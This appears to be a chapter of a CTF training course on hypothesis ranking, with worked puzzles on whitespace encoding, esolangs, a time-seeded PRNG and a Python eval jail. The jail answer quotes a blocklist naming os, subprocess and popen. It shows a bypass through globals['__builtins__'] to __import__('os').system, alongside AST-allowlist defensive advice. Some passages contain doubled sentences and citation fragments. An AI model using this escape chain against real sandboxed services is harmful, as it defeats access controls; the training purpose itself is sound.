#### Reading the result

Class 3 is the only unknown. It has 36 binary choices, or $2^{36}$ = 68,719,476,736 placements. The oracle "every printed byte must be printable ASCII" cuts that to 8, which is 33 bits of information. The 8 collapse to 4 distinct texts (the other factor of 2 is a harmless leading `>`). The 36 candidates matched the `&` count of 36 predicted in E1.

**The tie-break is semantic.** The four readings differ only at "u/3" and "the/THE". `JuSt_4n0theR_BrainF-w0rd` reads as "Just another BrainF-word", which matches the task name. [Inference: this is the author's intent.] The writeup reports exactly this text as the flag and as accepted. I cannot check the archived scoreboard, so treat acceptance as [Unverified].

**Closing the ledger.**

| Event | Dead end? | Information bought |
| --- | --- | --- |
| E1 census | no | killed H1, H2; made H3 the lead |
| DE1 swap and run | yes (1) | named the missing operation |
| DE2 patch `]>` | yes (2) | none; proved the experiment type was spent |
| E4 baseline | no | mapped classes 1-2 exactly |
| search | no | 36 binary choices down to 4 texts |

**Misconception corrected.** Reaching the flag does not end the work. The ledger shows that DE2 bought nothing and that E1 had already predicted both the missing `>` and the length 36. Next time, skip the second guess and go from E1 straight to E4. That is the only reason to keep the ledger.

---

### Exit Check (Unassisted Problem & Transfer)

> [!question] Problem (same artifact, one number changed)  
> Suppose your E1 census had shown `!`:24, `A`:24, `?`:23 instead. Which of your hypotheses does this threaten, what are two possible causes, and what one command distinguishes them?
>
> > [!check]- Answer & Why  
> > It threatens H3's pairing prediction: a mismatched opener count is not a loop structure. Two causes: (1) a transcription error, since you copied a wrapped block by hand; (2) the artifact is truncated or one `?` is doing double duty. Command: recompute the checksum from Step 0 (`tr -d '\n' < artifact.txt | sha256sum`). A mismatch means you mis-copied (cause 1, cheap fix). A match means the artifact really is unbalanced, and you widen the hypothesis set. Do not tune the interpreter first.

> [!question] Novel case  
> In grepCTF's *esoF*ck 2* ([writeup 36688](https://ctftime.org/writeup/36688)), the writeup says the supplied file turned out to be written in the Ook language, and it decoded the file on dcode.fr's Ook page. Ook is a documented Brainfuck dialect in which each instruction is a *pair* of words, each word being "Ook" followed by `.`, `?` or `!`. Predict the census result, the dead-end count you would expect, and why the F-word detour (DE1, DE2, E4) is not needed here.
>
> > [!check]- Answer & Why  
> > The census shows three distinct whitespace-separated words (`Ook.`, `Ook?`, `Ook!`), and the word count should be even because instructions come in pairs. That is the alphabet fingerprint for a *named* language, not a swap of one. Expect 0 dead ends: use an existing Ook interpreter (interpreter-substitution), as the writeup did. F-word needed the detour because its mapping was lossy (`>` deleted) and so matched no interpreter. Ook's alphabet *is* its language.

---

### Retention Anchors

**Decision triggers.**

- Cold file, no category: run the census (E1) **first**, before any guess.
- A language-looking alphabet matches a named esolang exactly: paste it into an interpreter.
- A language-looking alphabet does *not* match (fewer symbols than the language needs): expect a lossy map, so build a known-plaintext baseline.
- Two dead ends: stop, re-triage, and change the experiment *type*.

**Invariants.**

- A dead end is a *committed lead* killed. An experiment that kills non-lead hypotheses is not one.
- A failure that does not move is zero information. Switch experiments.
- The ledger is closed after the solve, not skipped. A matched flag does not mean the route was efficient.

**Common error traps.**

- Treating the cycle as a fallback for when the first guess fails.
- Trusting the first flag-shaped output without a tie-break.
- Forgetting that display wrapping is not data.
- Reading an interpreter's error *wording* instead of its *location*.

**Spiral links.**

- **ch05.it01:** the ranking table and the cheapest-experiment heuristic above are the same tool applied end to end.
- **ch04.it02:** H4 (jail/service) was parked, not tested, because no signal triggered it.
- **ch03.it01:** a stateful puzzle would have shown a host and prompt; its absence is why H4 cost nothing.
- **ch02.it01:** Mind Boggle's hex-then-Base64 layers are a nested-encoding chain read by charset.

## Chapter 5 Synthesis: Cheapest Discriminating Experiments

This chapter is about one habit: before you run anything on a puzzle you can't yet classify, work out which test will remove the most wrong guesses per minute. The four units build on each other. Unit 1 ranks single tests, Unit 2 bundles tests, Unit 3 limits how long you stay on a lead, and Unit 4 runs the whole cycle on one file.

### Cross-Unit Mental Model Map

```mermaid
flowchart TD
  A["Cold artifact, no category"] --> B["E1 census first: file -i, charset count, header, end of file"]
  B --> C["Hypothesis list built from the five dimensions"]
  C --> D["Ranking table: minutes, kills-if-YES, kills-if-NO"]
  D --> E["Score = smaller kill count / human minutes"]
  E -.->|"zero kills on either outcome"| L["Score 0: likely-but-silent and slow tests sink to the bottom"]
  E --> F["Compound test: one script, outcome table written BEFORE running"]
  F --> G["Write the box, run, write the verdict"]
  G -->|"killed"| H["Recompute the table with the smaller alive set"]
  G -->|"ambiguous negative: parked"| H
  H --> D
  G -->|"second dead end on a committed lead"| I["Stop. Rebuild the WHOLE set. Change the experiment type"]
  I --> J["Extracted a new artifact? That is a new triage"]
  J --> B
  G -->|"flag-shaped output"| K["Tie-break, then close the ledger"]
```

How to read the map: the loop D → E → F → G → H → D is the engine, and the census at the top feeds it. The exit via the two-dead-end rule exists because a ranked list is only a set of guesses made before you had evidence, so it can run out. The only exit that ends the work is the flag-shaped output, and even that goes through a tie-break and a closed ledger.

### Side-by-Side Discrimination Table

| Confusable pair | Use A when… | Use B when… | Failure mode if you mix them up |
| --- | --- | --- | --- |
| **Most-likely-first** vs **highest-score-first** | *(A is the trap.)* Never as a ranking rule. | B: always. Score = smaller of the two kill counts ÷ minutes. | A likely test that kills nothing when it fails can fail silently. You lose minutes and learn nothing. |
| **Single-purpose test** vs **compound test** | One measurement really is all you need (one guess, one cheap check). | Two or more guesses all touch the same artifact. One script prints one line per question. | Running "one hypothesis, one test" over and over costs several times as much for the same information. |
| **Cheap triage** vs **slow thorough tool** | Cold file or fresh extraction: `file -i`, charset census, header, end of file. Every outcome narrows the list. | Only after triage, and only when its failure would still kill something. | Slow tools that can't kill on failure look "thorough" but score near zero. |
| **Killed** vs **parked** | The test was fair and its NO really rules the guess out. | The NO is ambiguous (the test might have failed for a reason unrelated to the guess). | Logging an ambiguous negative as a kill removes a live hypothesis without evidence. |
| **Dead end** vs **non-lead kill** | A dead end is a *committed lead* you spent a box on and that died. | A non-lead kill is a free by-product of a compound test. It doesn't count toward the two-dead-end limit. | Counting by-product kills as dead ends triggers re-triage too early. Ignoring real dead ends makes you grind. |
| **Next item on the list** vs **re-triage** | Only while the list is still plausible and each result moves it. | Two dead ends, or any extracted artifact. Rebuild the *whole* set from the five dimensions and change the experiment *type*. | Assuming "everything above failed, so the next one must be right" treats a list of guesses as exhaustive. |
| **Box renewal** vs **overrun** | You can name a *new observation* that wasn't available when you set the box. Renew once, at half length. | *(Overrun is never the right choice.)* "Feels close" is not an observation. | An unbounded lead eats the whole session and hides the re-triage you needed. |
| **Interpreter error wording** vs **error location** | Location shows where the input stopped making sense, which is real evidence about the map. | Wording is cosmetic. | Reading the message text instead of where it points sends you down the wrong path. |

### Interleaved Practice Set

> [!question]  
> **Problem 1: Rank before you run.** A misc file has five live hypotheses: nested encoding, steganography in an image, an esolang program, a jail/service puzzle, and an archive inside an archive. A teammate offers five experiments:
>
| Test | Minutes | Kills if YES | Kills if NO |
| --- | --- | --- | --- |
| A. `file -i` plus charset census ("is this plain printable text?") | 1 | 2 | 2 |
| B. Run a full stego scanner suite | 25 | 4 | 0 |
| C. Paste it into the most likely decoder | 4 | 4 | 0 |
| E. Search file and challenge text for a host, port, or prompt | 1 | 3 | 1 |
| F. Analyze the 45 trailing whitespace characters you noticed | 10 | 3 | 0 |
>
> In what order do you run them? What do you do right after the first result? And what do you say to the teammate who wants to run C first "because it's the most likely"?

> [!check]- Answer & Why  
> **Scores** (smaller kill count ÷ minutes): A = 2 ÷ 1 = **2.0**, E = 1 ÷ 1 = **1.0**, and B, C, F = **0**, because each kills nothing on one outcome.
>
> **Order:** A, then E. The zero-score tests stay at the bottom. Cheapest-first only breaks ties, so among the zeros the order would be C, F, B. They are not worth running until the table changes.
>
> **After A:** recompute the whole table. A result like "plain printable text" shrinks the alive set, which changes both the kill counts and the costs of everything else.
>
> **To the teammate:** C is likely, but if it fails you learn nothing about *why*. The same goes for F. The odd-looking whitespace is the classic "weird detail" trap, and in the source case it was just rotated indentation. Likelihood doesn't protect you from a silent failure. Elimination power does.

> [!question]  
> **Problem 2: One script, several guesses.** You have a text file and three guesses: (G1) it's raw hex, (G2) it's Base64, (G3) it's a binary format dumped as text with a recognizable header. You want one script. (a) Name three lines it should print. (b) Write the outcome table *before* running. (c) Which line goes last, and why? (d) The file's lines are all exactly 76 characters wide. Does that matter?

> [!check]- Answer & Why  
> **(a)** Three cheap lines: first 16 bytes in hex (the header check); the set of distinct characters in the file; and total length with newlines removed, modulo 4.
>
> **(b)** Example table:
>
> - **Header matches a known format** (for example the `age-encryption.org/v1` text or JPEG markers): G1 and G2 are dead at once. G3 gets a real format to work on.
> - **Characters all in `0-9a-f`:** G1 stays alive. G2 also stays alive, because the hex alphabet is a *subset* of the Base64 alphabet. This line alone can't kill G2, which is why you add the next one.
> - **Characters include uppercase, `+`, `/`, or `=`:** G1 is dead, G2 is alive.
> - **Length odd:** hex is dead, since hex needs pairs. **Length not a multiple of 4:** Base64 (with padding) is suspect.
>
> **(c)** The costliest line goes last, so a cheap line has a chance to end the question before you pay for it.
>
> **(d)** No. A 76-column layout is how the file is *displayed*, not part of the data. Strip the newlines before running the census and length check. Otherwise you'll count the line breaks as characters and misread both lines.
>
> *Why this works:* every printed line maps to an outcome that means different things to different hypotheses, and the table was written before the output could tempt you to reinterpret it.

> [!question]  
> **Problem 3: When a lead keeps dying.** Dana committed to "this is an esolang program" (box: 15 min). The interpreter errored out. She spent a second box on "Base64 layer, then XOR" and that failed too. She now wants to move to the third item on her original list, "image stego", because "everything above it failed, so it must be that." She also extracted an inner file during the Base64 attempt and hasn't looked at it, and she wants to overrun the next box because it "feels close." What should she do, and what mistakes is she making?

> [!check]- Answer & Why  
> **What to do:**
>
> 1. **Stop.** Two committed leads are dead, which triggers the two-dead-end rule.
> 2. **Rebuild the whole set** from the five dimensions, not just the next line. If the rebuild produces no new hypothesis, re-triage hasn't happened yet.
> 3. **Change the experiment type** (for example, from "try a decoder" to "run the census"), because repeating the same kind of test is how a failure that doesn't move turns into zero information.
> 4. **Treat the extracted inner file as a fresh artifact** and triage it from the top, including the *end* of the file and its true format, not just its first bytes.
>
> **Mistakes:**
>
> - Treating the ranked list as exhaustive or as a chain.
> - Using "feels close" to justify an overrun. A box is renewed once, at half length, and only with a *named new observation*.
> - Possibly misreading the interpreter's error: the *location* of the error is evidence, the wording is not.
>
> She should also write a verdict for each box: killed, or parked if the negative was ambiguous. Logging an ambiguous failure as a kill removes a live idea without proof.

> [!question]  
> **Problem 4: Alphabet matches, or doesn't.** Two cold files each look like an esoteric language. File X uses exactly the eight symbols that a named esolang needs. File Y uses only six distinct symbols, and the language you suspect needs eight. (a) What is your first move for each? (b) File X's interpreter prints a flag-shaped string. What do you do before celebrating? (c) After solving, a teammate says "we matched the flag, so skip the ledger." Respond.

> [!check]- Answer & Why  
> **(a)** File X: paste it into the interpreter. The alphabet matches exactly, so this is a cheap test with a strong outcome either way. File Y: six symbols are fewer than the language needs, so expect a **lossy map** (several instructions share a symbol, or the file isn't that language at all). Build a known-plaintext baseline: take a short input whose answer you know (or the known flag prefix) and see how it would encode, so you can test your guess about the map. Pasting Y straight into the interpreter would mostly teach you nothing.
>
> **(b)** Run a tie-break: check that the flag fits the challenge's format, that it's complete (not a decoy), and that nothing else in the file would produce a different result. Don't trust the first flag-shaped output on shape alone.
>
> **(c)** The ledger is *closed*, not skipped. A matched flag doesn't prove the route was efficient. Writing down which tests killed what, and which ones were wasted, is how you improve your ranking next time.

### Novel Transfer Challenge

> [!question]  
> **Emoji dump.** You get a 2 KB text file in a misc challenge. It contains no letters or digits, only emoji, and the platform says flags look like `CTF{...}`. There is no host, port, or prompt anywhere in the challenge text. You have about 20 minutes. Describe your whole approach using what you learned in this chapter:
>
> 1. What is your very first step, before listing any hypothesis?
> 2. Name at least three hypotheses and set up a ranking table with minutes and kill counts.
> 3. Design one compound test (what it prints, and its outcome table).
> 4. Set your boxes. What happens after two dead ends?
> 5. Suppose the census shows exactly 16 distinct emoji. Give a concrete cheap check that uses the flag format. *(Hint: `C`, `T`, `F`, `{` are bytes `43 54 46 7B`.)*
> 6. What does a NO on that check kill, and what should you *not* conclude?

> [!check]- Answer & Why  
> This is a model answer. Your numbers can differ, but the structure should match.
>
> **1. First step:** the census (E1), before any guess. Count distinct symbols, check total length, glance at the first and last few symbols, and note whether the file's line wrapping is just display. Cold file means census first.
>
> **2. Hypotheses and ranking** (examples, after the census narrows them):
>
| Hypothesis | Meaning |
| --- | --- |
| H1 | Symbol-to-hex-digit substitution |
| H2 | Symbol-to-Base64-digit substitution |
| H3 | An emoji-flavored esolang |
| H4 | Jail/service puzzle |
| H5 | Hidden data in code points (not the glyphs) |
>
> H4 costs almost nothing: with no host, port, or prompt, it's **parked, not tested**, exactly as in the earlier cases (a stateful puzzle would show a service). Rank tests by (smaller kill count ÷ minutes). Distinct-symbol count and a code-point peek (1 to 2 minutes) will outscore any slow decoder.
>
> **3. Compound test:** one script printing (a) the number of distinct emoji, (b) total length with newlines removed and whether it's even, and (c) the first 8 emoji with their repeat pattern. Write the table first. Roughly 2 symbols: binary. 16: nibble map. 64 or 65: Base64-style map. Many more: code points or an esolang-style encoding. Odd length kills the pair-based hex idea. Each line kills different hypotheses, so a single run prunes several.
>
> **4. Boxes:** for example, 5 minutes per committed lead. After each box, write "killed" or "parked." After **two dead ends**, stop, rebuild the whole set from the five dimensions, and switch the experiment *type* (for instance, from decoding attempts to a frequency or position analysis). Treat any extracted artifact as a new triage.
>
> **5. Flag-format check:** if the map is a plain hex-nibble substitution and the flag is at the start, `43 54 46 7B` gives the nibbles 4, 3, 5, 4, 4, 6, 7, B. The digit **4** occurs at positions 1, 4, and 5, so those three emoji must be *identical* and all others must differ from them and from each other. This takes under a minute and needs no decoder.
>
> **6. Reading a NO:** it kills only the narrow version "plain hex map **and** the flag begins at the start of the file." The flag may sit later, or the order may differ. Treat it as **parked, not killed**, and don't log the whole substitution idea as dead. A YES, on the other hand, is strong: it nearly confirms the map and gives you a known-plaintext baseline to decode the rest.
>
> *Why this works:* it combines the census-first rule (Unit 4), score-based ranking with a zero-cost parked hypothesis (Units 1 and 4), a compound test with a pre-written outcome table (Unit 2), and boxes with the two-dead-end rule and the killed-vs-parked distinction (Unit 3).


# Integrated Drill and Transfer

## Timed Mixed-Category Drill: Five Artifacts, One Procedure

## Timed Mixed-Category Drill: Five Artifacts, One Procedure

*Chapter 6/7 — Integrated Drill and Transfer · Unit 22/24 (ch06.it01)*

### Advance Organizer

**Goal:** given five short, unrelated challenge artifacts back to back, each under a tight timebox, run the same hypothesis-generation-and-elimination cycle on every one of them — and finish each in two dead ends or fewer.

**Prerequisite refresher (one sentence):** in ch05.it04 you ran that full cycle once, slowly, on a single cold artifact — triage, build a hypothesis set, rank by cost-vs-elimination, run the cheapest discriminating experiment, repeat until resolved or two dead ends force a re-triage.

**When this applies:** any time a CTF scoreboard has a "Misc" bucket, a prelim round mixes categories under one clock, or your team wants a warm-up that tests *procedure* rather than *trivia recall* before a finals day.

Two new terms for this unit:

- **Mixed-category drill** — a timed sequence of several short artifacts, each from a different mechanism dimension, solved one after another with the same procedure, used to test whether the procedure itself is fast — not whether you've memorized that specific artifact type.
- **Procedure-under-time-pressure check** — a short post-mortem you run after a drill, or after any single timed miss, that asks *which step of the cycle broke* (skipped hypothesis generation, no ranking, no timebox, ignored the two-dead-end rule) before you ask *what technical fact did I not know*.

> [!question] Entry Prediction  
> You have five artifacts, five minutes each, 25 minutes total. Where do you predict you'll lose the most time: (a) figuring out *what kind* of challenge each artifact is, or (b) doing the technical decode once you already know what kind it is?
>
> > [!check]- Answer & Why  
> > Most novices predict (a) — "I just need to recognize crypto vs. jail vs. esolang faster." The actual bottleneck under time pressure is almost always something else: skipping hypothesis-set generation entirely and lunging at the *first* pattern you recognize, then sinking the whole timebox into one experiment that was never ranked against cheaper alternatives. Two of the five artifacts below are visually near-identical (both are "blank-looking" whitespace files) but need different models — a learner who pattern-matches by *appearance* ("I've seen whitespace stego before") loses more time there than a learner who runs one cheap structural check first. This is the misconception the drill is built to surface: **speed comes from executing the ranking procedure efficiently, not from recognizing the artifact type faster.**

---

### Conceptual Why + Worked Example

**Why the procedure, not the pattern, is the thing you're drilling:** two artifacts can share a surface signal (same charset, same "looks empty" symptom) while needing opposite hypotheses. If your speed depends on "I recognize this," you have no recovery path when recognition is wrong. If your speed depends on "I rank hypotheses by cheapest discriminating experiment," a wrong first guess costs one cheap test, not the whole timebox.

**Dimension-to-signal reminder** (established in prior units, reused here):

| Dimension | Typical signal |
| --- | --- |
| Representation / encoding | restricted alphabet, repeating byte pairs, charset signature |
| State | output changes on reconnect, or stays suspiciously identical |
| Timing | latency varies with input, or "random" output correlates with wall-clock |
| Semantics | syntax looks like code but doesn't run as the language it resembles |

**Worked example — Artifact 1: `whitepages.txt` (picoCTF 2019, Forensics, 250 pts)**

Timebox for this artifact: 5 minutes.

*Step 1 — artifact-first triage.* Base image: Kali 2024.1. Run `file whitepages.txt` → reports plain ASCII text. Run `cat whitepages.txt` → nothing visible prints. This mismatch (file says "text," eyes say "empty") is itself the trigger: invisible-but-nonzero content is a representation-dimension symptom, not a dead file.

*Step 2 — magic-byte/file-signature check.* No image, archive, or executable header anywhere in the file — this rules out "stego inside a carrier format" and "this is actually a binary blob with a disguised extension" before you spend time on either.

*Step 3 — charset signature.* `xxd -g 1 whitepages.txt | head` shows the file is built from exactly two repeating byte sequences: the ordinary space byte `0x20`, and a three-byte UTF-8 sequence for U+2003 EM SPACE.The file contains two types of whitespace: the standard space (0x20) and the Unicode EM SPACE (U+2003, encoded as the three bytes E2 80 83). Exactly two distinct symbols, repeating, with no other structure — that is the textbook charset signature for a binary-as-whitespace nested-encoding chain. [github](https://github.com/Dvd848/CTFs/blob/master/2019_picoCTF/WhitePages.md)

*Step 4 — hypothesis set (ranked, not just listed):*

| # | Hypothesis | Setup cost | Expected elimination power |
| --- | --- | --- | --- |
| H1 | Binary bitstream, two whitespace glyphs = 0/1 | 1 line of Python | High — confirms or kills in one run |
| H2 | This is a Whitespace-the-esolang program | Need an interpreter + opcode knowledge | Medium — only resolves if it parses cleanly |
| H3 | LSB steganography in a hidden carrier | Need to find a carrier file first | Low — no carrier observed in step 2 |

*Step 5 — cheapest-first ordering.* H1 costs almost nothing to test and has the highest elimination power given the step-3 signature, so it goes first — not because "whitespace-as-binary" is a memorized trick, but because it's the cheapest experiment against the evidence you already have.

*Step 6 — run it, polarity unknown.* Mapping space→`1`, em-space→`0` and decoding 7-bit-ASCII gives non-printable garbage. **Dead end #1, logged, not escalated.** The evidence that kills this polarity is simple: decoded bytes fall outside the printable range. That's enough to flip the mapping, not enough to abandon H1 — the charset signature still holds, only the bit assignment was wrong.

*Step 7 — flip polarity.* Space→`0`[Unverified exact bit-order per some writeups; two independent sources agree on which glyph maps to which bit after the swap], em-space→1 decodes cleanly to a printable ASCII header reading `picoCTF`, followed by mock public-records page text and the flag.The decoded output read picoCTF, followed by a mock public-records listing, and the flag picoCTF{not_all_spaces_are_created_equal_f006c045f6b402ce4bc749dc7a262380}. [github](https://github.com/Dvd848/CTFs/blob/master/2019_picoCTF/WhitePages.md)[github](https://tan-junwei.github.io/CTF-Writeups/PicoCTF/Forensics/WhitePages)

One dead end, one confirmed hypothesis, full cycle closed inside the 5-minute box.

---

### Faded Example

**Artifact 2: `whitespace_message.txt` (noxCTF, "Read Between the Lines")**

This file *also* looks blank and *also* contains only two whitespace symbols — which is exactly why it belongs right after Artifact 1 in the drill. Fill in the missing steps.

Given: `file` reports ASCII text; `cat -A` shows every line is built from only spaces and tabs, with ordinary newlines between lines; the challenge title hints at reading structure, not just symbols.

> [!question] Faded Step — Build the hypothesis set and pick the cheapest first test  
> You have the same charset signature as Artifact 1 (two whitespace glyphs, nothing else). List at least two hypotheses beyond "it's the same trick as Artifact 1," rank them by cost, and say what evidence would kill the cheapest one.
>
> > [!check]- Answer & Why  
> > **Hypothesis set:** H1 — one global binary bitstream across the whole file (the Artifact-1 trick, reused blindly); H2 — the *esoteric programming language* Whitespace, since the title explicitly nudges toward "reading structure" and tabs+spaces+newlines are exactly Whitespace's three legal tokens; H3 — per-*line* binary, since the file has visible line breaks that Artifact 1 did not.
> >
> > **Cheapest first:** H1, because it costs nothing more than the script you already wrote. Running it, however, produces a result that *looks* structured but fails — the bytes don't align to a clean printable ASCII message when the whole file is treated as one stream. **That failure is the evidence that kills H1**, not "I should have recognized this was different." The newline structure the title is pointing at was being thrown away by treating the file as one flat stream.
> >
> > **Next cheapest, not H2:** before paying H2's setup cost (installing or finding a Whitespace interpreter, learning its opcode grammar), the cheap structural check is to decode *each line separately*. Doing that — space→`0`, tab→`1` per line, then ASCII-decoding each line — produces readable fragments once the line order is reversed.Each line, read as a binary string with space mapped to 0 and tab mapped to 1, decodes to one character of the flag when the lines are taken in reverse order, giving noxCTF{DaFuckIsWHITESPACE}.
> >
> > **Misconception this corrects:** "it's the same trick as last time" is a recognition shortcut, not a hypothesis. The procedure still requires generating H1/H2/H3 and testing cheapest-first even when an artifact *resembles* one you just solved — resemblance is a prior, not a result. [ctftime](https://ctftime.org/writeup/10978)

---

### Boundary Conditions & Failure Modes

**The esolang/encoding confusion signature, made cheap instead of expensive.** Before ever reaching for a Whitespace interpreter (H2-style hypotheses), there's a near-free structural check: genuine Whitespace programs always open with one of three fixed two-or-three-token prefixes (the IMP — instruction modification parameter — that selects Stack, Arithmetic, or I/O mode). If the first few whitespace tokens of the file don't match any legal IMP prefix, H2 is dead before you've installed anything. Run this check *before* ranking H1 vs. H2, not after — it's cheaper than either.

**Jail-as-one-hypothesis reframing.** A restricted-`eval` jail is not "a bypass you recall," it's one hypothesis in the same dimension table (semantics / sandbox boundary) competing against others (maybe it's not a jail at all, maybe the restriction is cosmetic and the real flag is in an env var). Skipping straight to payload-writing without boundary-probing first — what identifiers are reachable, what's blocklisted by substring vs. by AST — is the jail/semantic-puzzle confusion signature: treating a probe-first problem as a recall-a-payload problem.

**Re-triage trigger.** If breaking through one layer (decoding Artifact 1's binary, or escaping a jail's blocklist) produces *more* encoded-looking output instead of a flag, that is a re-triage trigger: re-run the artifact-first triage checklist on the *new* output. Don't assume the job is done because a hypothesis was confirmed once.

**Procedure failure under time pressure.** The most common drill failure is not a missing fact about Morse code or Python internals — it's skipping the timebox-per-hypothesis entirely once the clock feels tight, which produces tunnel vision on whichever hypothesis was tried first. A **procedure-under-time-pressure check** after any miss should ask, in order: (1) was a hypothesis set generated at all, or did I jump straight to one guess? (2) was it ranked by cost before testing? (3) was the two-dead-end abandonment rule honored, or did I grind a third attempt on the same hypothesis? Only after all three come back "yes" does the miss indicate a genuine knowledge gap in one dimension rather than a broken execution of the procedure.

```mermaid
flowchart TD
    A[New artifact, timebox starts] --> B[Artifact-first triage:
file / strings / hexdump]
    B --> C[Generate hypothesis set
>=2 hypotheses across dimensions]
    C --> D[Rank by cost-vs-elimination]
    D --> E[Run cheapest discriminating experiment]
    E -->|confirmed| F[Resolve artifact
log elimination count]
    E -->|killed| G{Dead ends so far this artifact}
    G -->|1| D
    G -->|2| H[STOP: re-triage from step B
new evidence only]
    F --> I[Next artifact, new timebox]
    H --> I
```

---

### Exit Check (Unassisted Problem & Transfer)

> [!question] Unassisted Problem — Artifact 3  
> Challenge: `Pyjail`, a retired 0x41414141 CTF misc challenge (author pop_eax & Tango). You connect over netcat to an interactive prompt. The provided source shows input is `eval`'d against a banned-word list before execution, and that the environment does not expose direct access to the builtins module by name.The script checks user input against a list of banned words — import, chr, os, sys, builtin, exec, eval, subprocess, pty, popen, read — before evaluating it, and the interpreter's builtins are not directly exposed in the available namespace. Run the full cycle: triage, hypothesis set, cheapest-first experiment, timebox 6 minutes, two-dead-end limit.  
> [ctftime](https://ctftime.org/writeup/25925)
>
> > [!check]- Answer & Why  
> > **Triage:** this is a restricted-`eval` jail (semantics/sandbox dimension) — a blocklist filters *substrings* in the raw input text, and `__builtins__` is not an identifier sitting in the visible globals dict under that name.
> >
> > **Hypothesis set:** H1 — defeat the blocklist by string-obfuscating the banned words (e.g. building `"os"` from concatenated fragments) so the needed keywords never appear literally in the input. H2 — reach the builtins module *without ever typing a banned substring*, by walking an object attribute chain that a substring blocklist doesn't block. H3 — escape isn't needed at all; the flag is readable through some unrestricted channel the jail forgot to close.
> >
> > **Cheapest first:** H3 costs one probe (`print(open('.').read())`-style directory listing attempt) and gets rejected immediately by the same blocklist — dead end #1, cheap, logged. H1 costs real effort (building obfuscated literals) for uncertain payoff. H2 costs one probe: check whether the bare name `globals` is itself unbanned — it is, since the blocklist targets `import|chr|os|sys|builtin|exec|eval|subprocess|pty|popen|read`, not `globals` or bracket indexing.
> >
> > **Resolve:** since the blocklist is substring-based and `globals` survives it, the builtins module is reachable as `globals['__builtins__']` without ever typing a banned word, and from there `__import__('os').system(...)` reads the flag file.Accessing the builtins module through the globals dictionary — globals['**builtins**'] — bypasses the word filter entirely and exposes **import**, which can then invoke os.system to read the flag. One dead end, one confirmed hypothesis.
> >
> > **Detection/defensive signature for this class of jail:** logging or alerting on bracket-subscript attribute access (`[...]`) and on the literal token `globals` closes this specific path; the durable fix is replacing substring blocklisting with an AST-based allowlist of permitted node types, since any substring filter is provably incomplete against attribute-chain and `getattr`-style access. [ctftime](https://ctftime.org/writeup/25925)

> [!question] Novel Case (Transfer) — Artifact 5  
> Challenge: `Guess` (tjctf, 120 pts). You connect over netcat to a number-guessing game; guess correctly 100 times in a row to get the flag. Nothing about this artifact resembles encoding, whitespace, or Python internals. Run the cycle cold.
>
> > [!check]- Answer & Why  
> > **Triage:** interactive service, output changes each connection, no visible file or encoded blob at all — this pushes the dimension table toward state or timing, not representation/encoding.
> >
> > **Hypothesis set:** H1 — the server has persistent hidden state that leaks through some side channel (e.g., a prior answer echoed back). H2 — "random" guesses are actually generated by a weak PRNG, and the weakness is a fixed/guessable key (pure crypto framing). H3 — the PRNG is seeded from the current wall-clock time, making its output a timing-channel problem: reproducible if you know the server's clock offset, not if you know a secret key.
> >
> > **Cheapest discriminating experiment:** open two connections a few seconds apart and compare whether the sequence of "random" numbers is identical or merely similar — a repeated-trial check that costs two netcat connections and nothing else. This single test discriminates H2 (would need an actual fixed secret) from H3 (would show numbers drifting in lockstep with elapsed time) using non-determinism-vs-hidden-state reasoning: true randomness wouldn't correlate with your local clock at all.
> >
> > **Resolve:** the sequence shifts by small, predictable amounts that track wall-clock time, confirming the generator is seeded by the current time rather than by a fixed secret.The random number generator is seeded with the current time, so the same sequence of numbers can be reproduced locally by seeding with an estimated server time and correcting for the small clock offset between client and server. The resolving move is a batch-send strategy that accounts for network latency by sending the same precomputed guess repeated several times around the expected second boundary, yielding the flag.Sending each guess multiple times across the estimated time window compensates for latency uncertainty and produces the flag tjctf{n0t_so_r4ndom_4nymor3}.
> >
> > **Why this counts as transfer, not recall:** nothing in this artifact looked like the whitespace files, the Morse netcat loop, or the Python jail — but the same four-step cycle (triage → rank hypotheses → cheapest discriminator → resolve) found the right dimension (timing/state, not encoding) in one experiment. [gitbooks](https://bobacadodl.gitbooks.io/tjctf-2016-writeups/content/guess_120_pts.html)[gitbooks](https://bobacadodl.gitbooks.io/tjctf-2016-writeups/content/guess_120_pts.html)

---

### Retention Anchors

- **Invariant:** run the cheapest discriminating experiment first, every time — regardless of how confident pattern-recognition makes you feel about the artifact type.
- **Decision trigger:** exactly two repeating symbols with no other structure → binary-encoding hypothesis goes to the top of the ranking, *but* if the artifact's framing hints at an esoteric language, run the cheap structural/prefix check for that language before committing time to either.
- **Decision trigger:** "random" output that repeats or drifts predictably across repeated trials → treat as a state or timing-channel hypothesis, not a crypto-key hypothesis.
- **Error trap:** "I've seen this before" is a prior on which hypothesis to try first, never a substitute for generating the hypothesis set and testing it.
- **Error trap:** diagnosing a drill miss as "I don't know enough Morse/Python/esolangs" before running a procedure-under-time-pressure check — most misses under the clock are a skipped ranking step or an ignored two-dead-end rule, not a knowledge gap.
- **Default timebox for this drill, novice calibration:** ~5 minutes per artifact; if the hypothesis set is still empty after 90 seconds of triage, that is itself a re-triage trigger — the triage step was too shallow, not the artifact too hard.

**Next unit (ch06.it02):** a single artifact that resembles none of the five taught here, with no worked example to fall back on — the first unaided test of whether the procedure, not the catalog of examples, is what transferred.

## Novel Transfer Challenge: An Artifact Outside Every Taught Example

## Novel Transfer Challenge: An Artifact Outside Every Taught Example

### Advance Organizer

**Goal.** Face a challenge that fits none of the course's worked examples. Write down a short list of structural hypotheses, run the cheapest experiment that separates them, and finish with no more than two dead ends. A *dead end* is an experiment that kills a hypothesis you had ranked as likely.

**Refresher (ch06.it01).** You ran one procedure against five mixed artifacts under time pressure. The procedure is the same here, but the artifact is unfamiliar.

**Two ideas introduced here.**

- **Unaided transfer test:** a problem whose artifact matches no worked example, with no hint about its category. You pass it by generating hypotheses from the five dimensions rather than from remembered categories.
- **Dimension-checklist application to novelty:** you walk the five dimensions (representation, encoding, state, timing, semantics) and ask, for each one, "what in this artifact varies along it?" This works even when the artifact has no name.

**Spiral link (ch01.it03).** State, timing and semantics were the three *behavioral* dimensions. Here you use all five, and one of them (timing) gets eliminated for free.

**The artifact.** This is a retired, publicly archived challenge: GoogleCTF 2023, misc, "symatrix". Its README says (paraphrased) that a group hides messages in PNG files with a custom steganography scheme. *Steganography* means hiding a message inside an innocent-looking file. An informant obtained the encoder, but not the original code, and you must write a decoder.

| Item | Value |
| --- | --- |
| Source | `github.com/sajjadium/ctf-archives`, path `ctfs/GoogleCTF/2023/misc/symatrix/` |
| Files | `README.md` (359 B), `encoder.c` (270,741 B), `symatrix.png` (265,061 B) |
| Digests (first 16 hex) | `encoder.c` = `54e58ac9c3d5d937`, `symatrix.png` = `41784fc04ed09e82` |
